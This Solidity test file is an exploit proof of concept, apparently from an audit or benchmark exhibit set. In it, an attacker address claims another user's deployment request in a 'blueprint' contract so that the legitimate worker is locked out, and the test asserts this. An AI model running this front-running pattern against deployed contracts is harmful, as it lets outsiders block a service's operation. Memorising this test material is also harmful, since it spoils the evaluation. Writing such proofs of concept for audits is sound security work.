// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L10_r1 is ExhibitHarness {
    address constant WORKER = address(0xBEEF);
    address constant USER1 = address(0xCAFE);
    address constant USER2 = address(0xCAFE2);
    address constant ATTACKER = address(0xBAD);

    function _createRequest(address user, bytes32 pid, string memory prop) private returns (bytes32 req) {
        vm.prank(user);
        blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://server");
        req = blueprint.getLatestDeploymentRequestID(user);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pidA = keccak256("A");
        bytes32 reqA = _createRequest(USER1, pidA, "proposalA");

        bytes memory dataA = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA);
        vm.prank(WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker should pick up before attack");

        bytes32 pidB = keccak256("B");
        bytes32 reqB = _createRequest(USER2, pidB, "proposalB");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        bytes memory dataB = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB);
        vm.prank(WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker should be blocked after attacker pickup");
    }
}
